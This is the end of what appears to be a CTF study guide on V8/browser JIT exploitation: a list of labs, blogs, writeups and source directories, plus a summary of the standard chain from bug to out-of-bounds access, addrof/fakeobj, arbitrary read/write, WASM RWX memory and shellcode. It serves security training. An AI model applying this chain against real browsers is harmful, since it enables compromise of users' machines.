- **pwn.college "JS engine" module** — best free hands-on lab.
- **Andrea Biondo's "Browser exploitation" series** — clearest intro to V8.
- **Ret2 Systems blog** — V8 exploits.
- **starlabs.sg** — V8/WebKit research.
- **Phrack 70 article on V8** — internals deep dive.
- **0vercl0k / Saelo** — research GitHub.
- **Project Zero blog** — many V8 vulnerabilities documented.
- **Google CTF / RealWorld CTF / Pwn2Own writeups** — modern V8 chains.
- **V8 source code** — `src/objects/`, `src/compiler/`, `src/wasm/`.
- **abc1763613206 V8 exploit writeups** — CTF-focused.
- **chenaotian's V8 writeups (Chinese)** — newer techniques.
- **0xCC / faraz CTF blog** — beginner-friendly V8.
- **r4j0x00 V8 series** — step-by-step.
- **The V8 Maglev/Turbofan source** — for understanding optimizer.
- **WebAssembly spec** — for crafting WASM modules.

---

**Print this. Browser/JIT pwn is the highest-effort CTF category. Plan 10+ hours per challenge. The progression is universal: bug → OOB → addrof+fakeobj → AAR/AAW → WASM RWX → shellcode. Master the universal template (§5) — every challenge fills in the bug-specific stage 1 differently but stages 2–6 follow the same pattern.**
